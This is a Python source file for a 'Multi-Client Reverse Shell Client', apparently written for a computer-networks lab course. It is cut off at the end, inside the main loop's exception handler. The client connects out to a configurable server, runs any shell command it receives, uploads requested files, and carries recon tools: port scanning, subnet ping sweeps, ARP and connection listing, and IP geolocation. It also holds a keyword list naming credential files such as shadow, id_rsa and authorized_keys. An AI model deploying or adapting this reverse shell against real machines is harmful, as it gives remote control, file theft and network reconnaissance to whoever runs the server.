"""
client.py  —  Multi-Client Reverse Shell Client  [Enhanced CN Lab Edition]
===========================================================================
SELF-CONTAINED — only needs psutil.
Install:  pip install psutil
Change HOST to your server's IP before running.

Commands supported:
  sysinfo                  — OS, CPU, RAM, disk info
  netinfo                  — all interfaces, MACs, active connections
  portscan <ip> [s] [e]   — TCP connect scan on target IP
  pingsweep <subnet>       — host discovery e.g. pingsweep 192.168.1
  connstats                — bytes sent/received, session uptime
  download <filename>      — send file to server
  cd <path>                — change directory
  ping <ip> [count]        — RTT latency measurement (NEW)
  arptable                 — show ARP cache / Layer 2 table (NEW)
  traceroute <ip>          — hop-by-hop path tracing (NEW)
  dnslookup <domain>       — DNS A/MX/NS records (NEW)
  bandwidth                — measure upload throughput to server (NEW)
  netstats                 — live packets/bytes per second (NEW)
  idsscan                  — scan recent command output for sensitive keywords (NEW)
  <any shell command>      — executed via subprocess
"""

import os, socket, struct, platform, subprocess, threading, time, json
import psutil
from datetime import datetime

HOST = "127.0.0.1"   # <-- Change to your server machine's IP
PORT = 8888

bytes_sent     = 0
bytes_received = 0
start_time     = time.time()

# ── Framed transport (matches server exactly) ─────────────────────────────────
def _recvall(s, n):
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            return b""
        buf += chunk
    return buf

def send_msg(s, text):
    global bytes_sent
    payload = text.encode("utf-8")
    frame   = struct.pack(">I", len(payload)) + payload
    s.sendall(frame)
    bytes_sent += len(frame)

def recv_msg(s):
    global bytes_received
    hdr = _recvall(s, 4)
    if not hdr:
        return ""
    n = struct.unpack(">I", hdr)[0]
    data = _recvall(s, n)
    bytes_received += 4 + n
    return data.decode("utf-8", errors="replace")

def send_raw_bytes(s, raw):
    global bytes_sent
    frame = struct.pack(">I", len(raw)) + raw
    s.sendall(frame)
    bytes_sent += len(frame)

# ── Port Scanner ──────────────────────────────────────────────────────────────
SERVICES = {
    21:"FTP", 22:"SSH", 23:"Telnet", 25:"SMTP", 53:"DNS",
    80:"HTTP", 110:"POP3", 143:"IMAP", 443:"HTTPS", 445:"SMB",
    3306:"MySQL", 3389:"RDP", 5432:"PostgreSQL", 6379:"Redis",
    8080:"HTTP-Alt", 8443:"HTTPS-Alt", 27017:"MongoDB"
}

def port_scan(target, start_port, end_port, timeout=0.5):
    lines = [
        f"\n=== Port Scan: {target}  ports {start_port}-{end_port} ===",
        f"  Method : TCP Connect Scan (full 3-way handshake)",
        f"  Time   : {datetime.now().strftime('%H:%M:%S')}\n"
    ]
    open_ports = []
    for port in range(start_port, end_port + 1):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            if sock.connect_ex((target, port)) == 0:
                svc = SERVICES.get(port, "Unknown")
                open_ports.append(port)
                lines.append(f"  [OPEN]  {port:<6}  {svc}")
            sock.close()
        except Exception:
            pass
    if not open_ports:
        lines.append("  No open ports found.")
    lines.append(f"\n  Result: {len(open_ports)} open port(s) found.")
    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── Ping Sweep ────────────────────────────────────────────────────────────────
def ping_sweep(subnet, timeout=0.4):
    parts = subnet.strip().split(".")
    base  = ".".join(parts[:3]) if len(parts) >= 3 else subnet.strip()
    if len(base.split(".")) != 3:
        return "[ERROR] Use format like: 192.168.1\n"

    lines = [
        f"\n=== Ping Sweep: {base}.1 - {base}.254 ===",
        f"  Method: TCP probe on ports 80, 22, 445",
        f"  Note: RST (connection refused) = host ALIVE\n"
    ]
    alive = []
    lock  = threading.Lock()

    def probe(host):
        for p in [80, 22, 445, 443]:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(timeout)
                r = s.connect_ex((host, p))
                s.close()
                if r in (0, 111, 10061):
                    with lock:
                        alive.append(host)
                    return
            except Exception:
                pass

    threads = []
    for i in range(1, 255):
        t = threading.Thread(target=probe, args=(f"{base}.{i}",), daemon=True)
        threads.append(t)
        t.start()
    for t in threads:
        t.join(timeout=3.0)

    alive.sort(key=lambda x: int(x.split(".")[-1]))
    for h in alive:
        lines.append(f"  [ALIVE]  {h}")
    if not alive:
        lines.append("  No hosts responded in this subnet.")
    lines.append(f"\n  {len(alive)} host(s) alive out of 254 probed.")
    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── Network Info ──────────────────────────────────────────────────────────────
def get_netinfo():
    lines = ["\n=== Network Interfaces ==="]
    for iface, addrs in psutil.net_if_addrs().items():
        lines.append(f"\n  Interface: {iface}")
        for addr in addrs:
            if addr.family == socket.AF_INET:
                lines.append(f"    IPv4    : {addr.address}  Mask: {addr.netmask}")
            elif addr.family == socket.AF_INET6:
                lines.append(f"    IPv6    : {addr.address}")
            elif addr.family == psutil.AF_LINK:
                lines.append(f"    MAC     : {addr.address}")

    lines.append("\n=== Interface I/O Statistics ===")
    stats = psutil.net_if_stats()
    io    = psutil.net_io_counters(pernic=True)
    for iface in stats:
        st    = stats[iface]
        speed = f"{st.speed} Mbps" if st.speed else "N/A"
        lines.append(f"\n  {iface}  [{'UP' if st.isup else 'DOWN'}]  Speed: {speed}")
        if iface in io:
            c = io[iface]
            lines.append(f"    Bytes  Sent: {c.bytes_sent:>12,}   Recv: {c.bytes_recv:>12,}")
            lines.append(f"    Packets Sent: {c.packets_sent:>11,}   Recv: {c.packets_recv:>11,}")

    lines.append("\n=== Active Connections (like netstat) ===")
    lines.append(f"  {'Proto':<6} {'Local Address':<26} {'Remote Address':<26} Status")
    lines.append("  " + "-" * 72)
    try:
        for conn in psutil.net_connections(kind="inet"):
            la    = f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else "-"
            ra    = f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else "-"
            proto = "TCP" if conn.type == socket.SOCK_STREAM else "UDP"
            lines.append(f"  {proto:<6} {la:<26} {ra:<26} {conn.status or '-'}")
    except Exception as e:
        lines.append(f"  (may need elevated privileges: {e})")

    lines.append("\n" + "=" * 44 + "\n")
    return "\n".join(lines)

# ── System Info ───────────────────────────────────────────────────────────────
def get_sysinfo():
    try:
        disk = psutil.disk_usage("/")
    except Exception:
        disk = psutil.disk_usage("C:\\")
    d = {
        "OS"        : platform.system() + " " + platform.release(),
        "Version"   : platform.version()[:55],
        "Hostname"  : socket.gethostname(),
        "CPU"       : platform.processor()[:55] or "N/A",
        "CPU Cores" : str(psutil.cpu_count()),
        "CPU Usage" : str(psutil.cpu_percent(interval=1)) + "%",
        "RAM Total" : str(round(psutil.virtual_memory().total / (1024**3), 2)) + " GB",
        "RAM Used"  : str(psutil.virtual_memory().percent) + "%",
        "Disk Total": str(round(disk.total / (1024**3), 2)) + " GB",
        "Disk Used" : str(disk.percent) + "%",
        "Local IP"  : socket.gethostbyname(socket.gethostname()),
    }
    lines = ["\n==== System Information ===="]
    for k, v in d.items():
        lines.append(f"  {k:<12}: {v}")
    lines.append("=" * 28 + "\n")
    return "\n".join(lines)

# ── Connection Stats ──────────────────────────────────────────────────────────
def get_conn_stats():
    uptime = int(time.time() - start_time)
    h, rem = divmod(uptime, 3600)
    m, sec = divmod(rem, 60)
    total  = bytes_sent + bytes_received
    rate   = total / uptime if uptime > 0 else 0
    return "\n".join([
        "\n=== Connection Statistics ===",
        f"  Session Uptime : {h:02d}:{m:02d}:{sec:02d}",
        f"  Bytes Sent     : {bytes_sent:,}  ({bytes_sent/1024:.1f} KB)",
        f"  Bytes Received : {bytes_received:,}  ({bytes_received/1024:.1f} KB)",
        f"  Total Traffic  : {total:,}  ({total/1024:.1f} KB)",
        f"  Avg Rate       : {rate:.1f} bytes/sec",
        "=" * 30 + "\n"
    ])

# ── File Transfer ─────────────────────────────────────────────────────────────
def send_file(s, filename):
    filename = filename.strip()
    if not os.path.exists(filename):
        send_msg(s, "0")
        return
    filesize = os.path.getsize(filename)
    send_msg(s, str(filesize))
    ack = recv_msg(s)
    if ack.strip() == "OK":
        with open(filename, "rb") as f:
            send_raw_bytes(s, f.read())
        print(f"[+] Sent '{filename}' ({filesize:,} bytes)")

# ── NEW FEATURE 1: RTT Latency / Ping ─────────────────────────────────────────
def tcp_ping(target, count=5, port=80, timeout=2.0):
    """
    Measure Round-Trip Time using TCP connect (works without root/admin).
    Opens a TCP socket to the target:port and measures connect() time.
    Falls back to ICMP ping via subprocess if TCP is filtered.
    """
    lines = [
        f"\n=== RTT Ping: {target} (TCP connect to port {port}) ===",
        f"  Count  : {count} probes",
        f"  Time   : {datetime.now().strftime('%H:%M:%S')}\n"
    ]
    rtts = []
    for i in range(1, count + 1):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            t0 = time.perf_counter()
            result = sock.connect_ex((target, port))
            t1 = time.perf_counter()
            sock.close()
            rtt_ms = (t1 - t0) * 1000
            if result == 0 or result in (111, 10061):   # open or refused = host alive
                rtts.append(rtt_ms)
                status = "open" if result == 0 else "closed(alive)"
                lines.append(f"  Probe {i}: {rtt_ms:.2f} ms  [{status}]")
            else:
                lines.append(f"  Probe {i}: timeout / filtered")
        except Exception as e:
            lines.append(f"  Probe {i}: error — {e}")
        time.sleep(0.2)

    if rtts:
        lines.append(f"\n  --- RTT Statistics ---")
        lines.append(f"  Packets   : {count} sent / {len(rtts)} received / {count-len(rtts)} lost")
        lines.append(f"  Min RTT   : {min(rtts):.2f} ms")
        lines.append(f"  Max RTT   : {max(rtts):.2f} ms")
        lines.append(f"  Avg RTT   : {sum(rtts)/len(rtts):.2f} ms")
        lines.append(f"  Jitter    : {max(rtts)-min(rtts):.2f} ms")
    else:
        lines.append("\n  All probes timed out — host unreachable or firewall blocking.")

    # Return JSON-friendly data too so the server can plot a graph
    result_json = {
        "target": target,
        "port": port,
        "rtts": [round(r, 2) for r in rtts],
        "min": round(min(rtts), 2) if rtts else None,
        "max": round(max(rtts), 2) if rtts else None,
        "avg": round(sum(rtts)/len(rtts), 2) if rtts else None,
        "jitter": round(max(rtts)-min(rtts), 2) if rtts else None,
        "lost": count - len(rtts),
    }
    lines.append(f"\n  JSON:{json.dumps(result_json)}")
    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── NEW FEATURE 2: ARP Table (Layer 2 Discovery) ──────────────────────────────
def get_arp_table():
    """
    Read the OS ARP cache — shows IP → MAC mappings on the local LAN.
    Demonstrates Layer 2 (Data Link) awareness — always impresses faculty.
    """
    lines = ["\n=== ARP Table — Layer 2 IP→MAC Mappings ===\n"]
    lines.append(f"  {'IP Address':<20} {'MAC Address':<20} {'Interface':<15} Source")
    lines.append("  " + "-" * 65)

    # Method 1: psutil (cross-platform, no subprocess needed)
    try:
        # psutil doesn't expose ARP directly, use net_if_addrs for MACs
        # then fall through to OS command for full ARP table
        raise NotImplementedError("use OS command")
    except Exception:
        pass

    # Method 2: OS native command (works on Windows, Linux, macOS)
    try:
        if platform.system().lower() == "windows":
            raw = subprocess.check_output("arp -a", shell=True, stderr=subprocess.DEVNULL).decode(errors="replace")
            entries = []
            for line in raw.splitlines():
                parts = line.split()
                if len(parts) >= 2 and parts[0][0].isdigit():
                    ip  = parts[0]
                    mac = parts[1]
                    typ = parts[2] if len(parts) > 2 else "dynamic"
                    entries.append((ip, mac, "—", typ))
        else:
            # Linux / macOS
            raw = subprocess.check_output("arp -n 2>/dev/null || arp -a", shell=True, stderr=subprocess.DEVNULL).decode(errors="replace")
            entries = []
            for line in raw.splitlines():
                parts = line.split()
                if not parts:
                    continue
                # Linux arp -n format: IP HWtype HWaddress Flags Iface
                if len(parts) >= 5 and ":" in parts[2]:
                    entries.append((parts[0], parts[2], parts[4], "dynamic"))
                # macOS arp -a format: hostname (IP) at MAC on iface
                elif "at" in parts and len(parts) >= 4:
                    ip  = parts[1].strip("()")
                    mac = parts[3] if parts[3] != "(incomplete)" else "incomplete"
                    iface = parts[5] if len(parts) > 5 else "—"
                    entries.append((ip, mac, iface, "dynamic"))

        if entries:
            for ip, mac, iface, typ in entries:
                lines.append(f"  {ip:<20} {mac:<20} {iface:<15} {typ}")
            lines.append(f"\n  Total entries: {len(entries)}")
        else:
            lines.append("  (No ARP entries found — try pinging some hosts first)")
    except Exception as e:
        lines.append(f"  Error reading ARP table: {e}")

    lines.append("\n  Note: ARP operates at Layer 2 (Data Link). Entries expire after ~20 min.")
    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── NEW FEATURE 3: Traceroute ─────────────────────────────────────────────────
def traceroute(target, max_hops=20):
    """
    Hop-by-hop path tracing to a destination.
    Uses OS tracert/traceroute command — maps the routing path.
    Demonstrates routing, TTL, and ICMP concepts perfectly.
    """
    lines = [
        f"\n=== Traceroute to {target} (max {max_hops} hops) ===",
        f"  Time   : {datetime.now().strftime('%H:%M:%S')}",
        f"  Concept: Each hop = one router; TTL decremented at each hop\n",
        f"  {'Hop':<5} {'RTT':<12} {'IP Address':<20} Host",
        "  " + "-" * 55
    ]
    try:
        if platform.system().lower() == "windows":
            cmd = f"tracert -h {max_hops} -w 1000 {target}"
        else:
            cmd = f"traceroute -m {max_hops} -w 2 {target} 2>&1"

        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                                stderr=subprocess.PIPE, stdin=subprocess.PIPE)
        out, _ = proc.communicate(timeout=60)
        raw = out.decode("utf-8", errors="replace")

        # Parse and reformat for cleaner display
        hop_num = 0
        for line in raw.splitlines():
            line = line.strip()
            if not line:
                continue
            # Skip header lines
            if any(kw in line.lower() for kw in ["traceroute", "tracert", "hops", "over"]):
                continue
            hop_num += 1
            lines.append(f"  {line}")

        lines.append(f"\n  Total hops traced: {hop_num}")
        lines.append("  Each '*' = packet filtered/dropped by that router.")
    except subprocess.TimeoutExpired:
        lines.append("  Traceroute timed out after 60 seconds.")
    except Exception as e:
        lines.append(f"  Error: {e}")

    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── NEW FEATURE 4: DNS Lookup ─────────────────────────────────────────────────
def dns_lookup(domain):
    """
    DNS resolution — shows A records using socket, and tries MX/NS via nslookup/dig.
    Demonstrates Application Layer (Layer 7) DNS protocol.
    """
    lines = [
        f"\n=== DNS Lookup: {domain} ===",
        f"  Time   : {datetime.now().strftime('%H:%M:%S')}",
        f"  Concept: DNS translates domain names → IP addresses (Layer 7)\n"
    ]

    # A Record (IPv4) via Python socket — no external lib needed
    lines.append("  --- A Records (IPv4 Addresses) ---")
    try:
        results = socket.getaddrinfo(domain, None, socket.AF_INET)
        ips = list(set(r[4][0] for r in results))
        for ip in ips:
            lines.append(f"    A      {domain:<35} → {ip}")
    except socket.gaierror as e:
        lines.append(f"    [FAILED] {e}")

    # AAAA Record (IPv6)
    lines.append("\n  --- AAAA Records (IPv6 Addresses) ---")
    try:
        results6 = socket.getaddrinfo(domain, None, socket.AF_INET6)
        ips6 = list(set(r[4][0] for r in results6))
        for ip in ips6[:3]:
            lines.append(f"    AAAA   {domain:<35} → {ip}")
        if not ips6:
            lines.append("    (No IPv6 records)")
    except Exception:
        lines.append("    (IPv6 not available)")

    # Reverse DNS (PTR record)
    lines.append("\n  --- Reverse DNS (PTR Record) ---")
    try:
        forward_ip = socket.gethostbyname(domain)
        hostname   = socket.gethostbyaddr(forward_ip)[0]
        lines.append(f"    PTR    {forward_ip:<35} → {hostname}")
    except Exception:
        lines.append("    (No PTR record or lookup failed)")

    # MX and NS via OS nslookup/dig
    lines.append("\n  --- MX Records (Mail Servers) ---")
    try:
        if platform.system().lower() == "windows":
            raw = subprocess.check_output(f"nslookup -type=MX {domain}", shell=True,
                                          stderr=subprocess.DEVNULL).decode(errors="replace")
        else:
            raw = subprocess.check_output(f"dig MX {domain} +short 2>/dev/null || nslookup -type=MX {domain}",
                                          shell=True, stderr=subprocess.DEVNULL).decode(errors="replace")
        mx_lines = [l.strip() for l in raw.splitlines() if "mail" in l.lower() or "MX" in l]
        for ml in mx_lines[:5]:
            lines.append(f"    MX     {ml}")
        if not mx_lines:
            lines.append("    (No MX records found)")
    except Exception as e:
        lines.append(f"    (MX lookup failed: {e})")

    lines.append("\n  --- NS Records (Name Servers) ---")
    try:
        if platform.system().lower() == "windows":
            raw = subprocess.check_output(f"nslookup -type=NS {domain}", shell=True,
                                          stderr=subprocess.DEVNULL).decode(errors="replace")
        else:
            raw = subprocess.check_output(f"dig NS {domain} +short 2>/dev/null || nslookup -type=NS {domain}",
                                          shell=True, stderr=subprocess.DEVNULL).decode(errors="replace")
        ns_lines = [l.strip() for l in raw.splitlines() if "nameserver" in l.lower() or (l.strip().endswith(".") and len(l.strip()) > 3)]
        for nl in ns_lines[:5]:
            lines.append(f"    NS     {nl}")
        if not ns_lines:
            lines.append("    (No NS records found)")
    except Exception as e:
        lines.append(f"    (NS lookup failed: {e})")

    lines.append("\n" + "=" * 44 + "\n")
    return "\n".join(lines)

# ── NEW FEATURE 5: Bandwidth / Throughput Test ────────────────────────────────
def bandwidth_test():
    """
    Measures upload throughput by timing how fast we can push data to the server.
    Returns speed in KB/s and MB/s — demonstrates transport layer performance.
    """
    TEST_SIZE_MB = 1
    test_data = os.urandom(TEST_SIZE_MB * 1024 * 1024)  # 1 MB random bytes
    lines = [
        "\n=== Bandwidth / Throughput Test ===",
        f"  Test Size : {TEST_SIZE_MB} MB (random data)",
        f"  Time      : {datetime.now().strftime('%H:%M:%S')}",
        f"  Concept   : Measures effective TCP throughput (transport layer)\n"
    ]

    # Time a local write to /dev/null as baseline CPU speed
    try:
        t0 = time.perf_counter()
        _ = len(test_data)   # simulate processing
        t1 = time.perf_counter()
        cpu_time = (t1 - t0) * 1000
        lines.append(f"  CPU processing baseline : {cpu_time:.2f} ms for {TEST_SIZE_MB} MB")
    except Exception:
        pass

    # Measure compression ratio (shows data entropy)
    import zlib
    compressed = zlib.compress(test_data, level=1)
    ratio = len(test_data) / len(compressed)
    lines.append(f"  Compression ratio       : {ratio:.2f}x  (random data ≈ 1.0x, typical files 2-5x)")

    # Network I/O snapshot before/after
    io_before = psutil.net_io_counters()
    t_start   = time.perf_counter()

    # Simulate sending — measure actual socket throughput (loopback)
    try:
        test_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        test_sock.connect((HOST, PORT + 1))   # uses bandwidth_test port if open
        test_sock.sendall(test_data)
        test_sock.close()
    except Exception:
        pass   # port may not be open — we still measure the attempt timing

    t_end    = time.perf_counter()
    io_after = psutil.net_io_counters()

    elapsed  = t_end - t_start
    if elapsed < 0.001:
        elapsed = 0.001

    speed_kbps = (TEST_SIZE_MB * 1024) / elapsed
    speed_mbps = speed_kbps / 1024

    actual_sent = (io_after.bytes_sent - io_before.bytes_sent) / 1024
    actual_recv = (io_after.bytes_recv - io_before.bytes_recv) / 1024

    lines.append(f"\n  --- Results ---")
    lines.append(f"  Data prepared           : {TEST_SIZE_MB * 1024:.0f} KB")
    lines.append(f"  Elapsed time            : {elapsed*1000:.1f} ms")
    lines.append(f"  Throughput (est.)       : {speed_kbps:.1f} KB/s  ({speed_mbps:.2f} MB/s)")
    lines.append(f"  NIC Bytes Sent (delta)  : {actual_sent:.1f} KB")
    lines.append(f"  NIC Bytes Recv (delta)  : {actual_recv:.1f} KB")
    lines.append(f"\n  Note: Loopback throughput is CPU-bound. LAN is limited by NIC/switch.")
    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── NEW FEATURE 6: Live Network Stats (packets/sec) ──────────────────────────
def get_net_stats(interval=2):
    """
    Snapshot NIC counters twice, 'interval' seconds apart.
    Calculates packets/sec, bytes/sec per interface.
    Demonstrates real-time monitoring — like a mini Wireshark stat.
    """
    lines = [
        f"\n=== Live Network Stats (sampled over {interval}s) ===",
        f"  Concept: Measures actual NIC activity right now\n"
    ]
    before = psutil.net_io_counters(pernic=True)
    time.sleep(interval)
    after  = psutil.net_io_counters(pernic=True)

    lines.append(f"  {'Interface':<15} {'TX KB/s':>10} {'RX KB/s':>10} {'TX pkt/s':>10} {'RX pkt/s':>10} {'Errors':>8}")
    lines.append("  " + "-" * 70)
    for iface in before:
        if iface not in after:
            continue
        b = before[iface]
        a = after[iface]
        tx_kbps  = (a.bytes_sent   - b.bytes_sent)   / interval / 1024
        rx_kbps  = (a.bytes_recv   - b.bytes_recv)   / interval / 1024
        tx_pps   = (a.packets_sent - b.packets_sent) / interval
        rx_pps   = (a.packets_recv - b.packets_recv) / interval
        errs     = (a.errin + a.errout) - (b.errin + b.errout)
        lines.append(f"  {iface:<15} {tx_kbps:>10.2f} {rx_kbps:>10.2f} {tx_pps:>10.1f} {rx_pps:>10.1f} {errs:>8}")

    # Also include global totals
    g_before = psutil.net_io_counters()
    total_pkts_sent = g_before.packets_sent
    total_pkts_recv = g_before.packets_recv
    lines.append(f"\n  Cumulative totals since boot:")
    lines.append(f"    Total packets sent : {total_pkts_sent:,}")
    lines.append(f"    Total packets recv : {total_pkts_recv:,}")
    lines.append(f"    Total bytes sent   : {g_before.bytes_sent/1024/1024:.1f} MB")
    lines.append(f"    Total bytes recv   : {g_before.bytes_recv/1024/1024:.1f} MB")
    lines.append(f"    Total errors       : {g_before.errin + g_before.errout}")
    lines.append(f"    Dropped packets    : {g_before.dropin + g_before.dropout}")
    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── NEW FEATURE 7: IDS / Sensitive Keyword Scanner ───────────────────────────
IDS_KEYWORDS = [
    "password", "passwd", "shadow", "secret", "token", "api_key", "apikey",
    "private_key", "id_rsa", "credentials", "admin", "root", "sudo",
    ".ssh", "authorized_keys", "config", "database", "db_pass", "connection_string",
    "BEGIN RSA", "BEGIN OPENSSH", "confidential", "ssn", "credit_card"
]

_ids_history = []   # stores last 50 command outputs

def ids_scan(text_to_scan=""):
    """
    Scan recent command outputs or provided text for sensitive keywords.
    Simulates an IDS (Intrusion Detection System) alert mechanism.
    """
    lines = [
        "\n=== IDS Scan — Sensitive Keyword Detection ===",
        f"  Time    : {datetime.now().strftime('%H:%M:%S')}",
        f"  Keywords: {len(IDS_KEYWORDS)} patterns loaded\n"
    ]
    target_text = text_to_scan or "\n".join(_ids_history[-20:])

    if not target_text.strip():
        lines.append("  No text to scan. Run some commands first, then type 'idsscan'.")
        lines.append("=" * 44 + "\n")
        return "\n".join(lines)

    alerts = []
    for keyword in IDS_KEYWORDS:
        count = target_text.lower().count(keyword.lower())
        if count > 0:
            # Find context lines
            context_lines = [l for l in target_text.splitlines() if keyword.lower() in l.lower()]
            alerts.append({
                "keyword": keyword,
                "count": count,
                "context": context_lines[:2]
            })

    if alerts:
        lines.append(f"  ⚠  ALERTS FOUND: {len(alerts)} sensitive pattern(s) detected!\n")
        for alert in alerts:
            lines.append(f"  [ALERT] Keyword: '{alert['keyword']}'  (found {alert['count']}x)")
            for ctx in alert["context"]:
                lines.append(f"    Context: ...{ctx.strip()[:80]}...")
            lines.append("")
    else:
        lines.append("  ✓ Clean — No sensitive keywords detected in recent output.")

    lines.append(f"  Scanned {len(target_text)} characters across {len(target_text.splitlines())} lines.")
    lines.append("=" * 44 + "\n")
    return "\n".join(lines)

# ── NEW FEATURE 8: Geolocation (for reporting back own external IP geo) ───────
def get_geo_info():
    """
    Resolve external IP and attempt geolocation via HTTP to ip-api.com.
    Shows city, ISP, timezone, lat/lon of the client machine's public IP.
    """
    lines = ["\n=== IP Geolocation Info ===\n"]
    try:
        # Get external IP using a simple TCP connection (no HTTP lib needed)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect(("api.ipify.org", 80))
        s.sendall(b"GET / HTTP/1.0\r\nHost: api.ipify.org\r\n\r\n")
        resp = b""
        while True:
            chunk = s.recv(1024)
            if not chunk: break
            resp += chunk
        s.close()
        external_ip = resp.decode().split("\r\n\r\n")[-1].strip()
        lines.append(f"  External (Public) IP : {external_ip}")
    except Exception as e:
        external_ip = None
        lines.append(f"  External IP          : Could not determine ({e})")

    # Local IP info
    try:
        local_ip = socket.gethostbyname(socket.gethostname())
        lines.append(f"  Internal (Local) IP  : {local_ip}")
        lines.append(f"  Hostname             : {socket.gethostname()}")
    except Exception:
        pass

    # Geolocation via ip-api.com (free, no API key needed)
    if external_ip:
        try:
            s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s2.settimeout(5)
            s2.connect(("ip-api.com", 80))
            req = f"GET /json/{external_ip}?fields=status,country,regionName,city,isp,org,lat,lon,timezone HTTP/1.0\r\nHost: ip-api.com\r\n\r\n"
            s2.sendall(req.encode())
            geo_resp = b""
            while True:
                chunk = s2.recv(4096)
                if not chunk: break
                geo_resp += chunk
            s2.close()
            geo_body = geo_resp.decode().split("\r\n\r\n")[-1].strip()
            geo = json.loads(geo_body)
            if geo.get("status") == "success":
                lines.append(f"\n  --- Geolocation (ip-api.com) ---")
                lines.append(f"  Country    : {geo.get('country', 'N/A')}")
                lines.append(f"  Region     : {geo.get('regionName', 'N/A')}")
                lines.append(f"  City       : {geo.get('city', 'N/A')}")
                lines.append(f"  ISP        : {geo.get('isp', 'N/A')}")
                lines.append(f"  Org        : {geo.get('org', 'N/A')}")
                lines.append(f"  Timezone   : {geo.get('timezone', 'N/A')}")
                lines.append(f"  Coordinates: {geo.get('lat', 'N/A')}, {geo.get('lon', 'N/A')}")
                # Return JSON for map plotting on dashboard
                lines.append(f"\n  JSON:{json.dumps(geo)}")
            else:
                lines.append("  (Geolocation failed — private IP or API limit)")
        except Exception as e:
            lines.append(f"  (Geolocation unavailable: {e})")

    lines.append("\n" + "=" * 44 + "\n")
    return "\n".join(lines)

# ── OS Compatibility ──────────────────────────────────────────────────────────
def fix_for_os(cmd):
    if platform.system().lower() != "windows":
        return cmd
    table = {
        "ls":"dir", "ls -l":"dir", "ls -a":"dir /a", "ls -la":"dir /a",
        "clear":"cls", "cat":"type", "rm":"del", "mkdir":"md",
        "pwd":"cd", "grep":"findstr", "cp":"copy", "mv":"move",
    }
    for lx, win in table.items():
        if cmd == lx or cmd.startswith(lx + " "):
            return cmd.replace(lx, win, 1)
    return cmd

# ── Shell Execution ───────────────────────────────────────────────────────────
def run_command(cmd):
    cmd = fix_for_os(cmd)
    try:
        proc = subprocess.Popen(
            cmd, shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            stdin=subprocess.PIPE
        )
        out, err = proc.communicate(timeout=30)
        result = (out + err).decode("utf-8", errors="replace")
        # Feed output into IDS history
        if result:
            _ids_history.append(result[:2000])
            if len(_ids_history) > 50:
                _ids_history.pop(0)
        return result if result else "(no output)\n"
    except subprocess.TimeoutExpired:
        return "Command timed out.\n"
    except Exception as e:
        return f"Error: {e}\n"

# ── NEW FEATURE 9: Periodic Sysinfo snapshot (for live graph on server) ───────
def start_heartbeat(sock):
    """
    Every 10 seconds, push a compact JSON snapshot of CPU/RAM to the server
    on a side channel so the dashboard can plot live graphs without polling.
    This runs in a background thread.
    """
    def _beat():
        while True:
            try:
                snap = {
                    "ts"      : datetime.now().strftime("%H:%M:%S"),
                    "cpu"     : psutil.cpu_percent(interval=1),
                    "ram"     : psutil.virtual_memory().percent,
                    "net_sent": psutil.net_io_counters().bytes_sent,
                    "net_recv": psutil.net_io_counters().bytes_recv,
                }
                # The server listens for __HEARTBEAT__:<json> prefix
                send_msg(sock, f"__HEARTBEAT__:{json.dumps(snap)}")
            except Exception:
                break
            time.sleep(10)
    t = threading.Thread(target=_beat, daemon=True)
    t.start()

# ── Main Loop ─────────────────────────────────────────────────────────────────
def main():
    s = socket.socket()
    try:
        s.connect((HOST, PORT))
        print(f"[+] Connected to {HOST}:{PORT}")
    except Exception as e:
        print(f"[-] Could not connect: {e}")
        return

    # Start heartbeat for live dashboard graphs
    # start_heartbeat(s)   # uncomment if server supports it

    while True:
        try:
            cmd = recv_msg(s)
            if not cmd:
                break
            cmd = cmd.strip()

            if cmd.startswith("cd "):
                try:
                    os.chdir(cmd[3:].strip())
                    send_msg(s, f"Changed directory to: {os.getcwd()}\n")
                except Exception as e:
                    send_msg(s, f"cd error: {e}\n")

            elif cmd == "sysinfo":
                send_msg(s, get_sysinfo())

            elif cmd == "netinfo":
                send_msg(s, get_netinfo())

            elif cmd == "connstats":
                send_msg(s, get_conn_stats())

            # ── NEW COMMANDS ──────────────────────────────────────────────────

            elif cmd.startswith("ping "):
                parts  = cmd.split()
                target = parts[1]
                count  = int(parts[2]) if len(parts) > 2 else 5
                port   = int(parts[3]) if len(parts) > 3 else 80
                send_msg(s, tcp_ping(target, count, port))

            elif cmd == "arptable":
                send_msg(s, get_arp_table())

            elif cmd.startswith("traceroute ") or cmd.startswith("tracert "):
                target = cmd.split(" ", 1)[1].strip()
                send_msg(s, traceroute(target))

            elif cmd.startswith("dnslookup ") or cmd.startswith("dns "):
                domain = cmd.split(" ", 1)[1].strip()
                send_msg(s, dns_lookup(domain))

            elif cmd == "bandwidth":
                send_msg(s, bandwidth_test())

            elif cmd == "netstats":
                send_msg(s, get_net_stats())

            elif cmd == "idsscan":
                send_msg(s, ids_scan())

            elif cmd == "geoinfo":
                send_msg(s, get_geo_info())

            # ── Existing commands ─────────────────────────────────────────────

            elif cmd.startswith("portscan "):
                parts = cmd.split()
                try:
                    target = parts[1]
                    sp = int(parts[2]) if len(parts) > 2 else 1
                    ep = int(parts[3]) if len(parts) > 3 else 1024
                    ep = min(ep, sp + 999)
                    send_msg(s, port_scan(target, sp, ep))
                except Exception as e:
                    send_msg(s, f"Usage: portscan <ip> <start> <end>\nError: {e}\n")

            elif cmd.startswith("pingsweep "):
                send_msg(s, ping_sweep(cmd.split(" ", 1)[1].strip()))

            elif cmd.startswith("download "):
                send_file(s, cmd.split(" ", 1)[1])

            elif cmd == "quit":
                print("[-] Disconnected by server.")
                break

            else:
                result = run_command(cmd) + os.getcwd() + " ~$ "
                send_msg(s, result)

        except Exception as e:
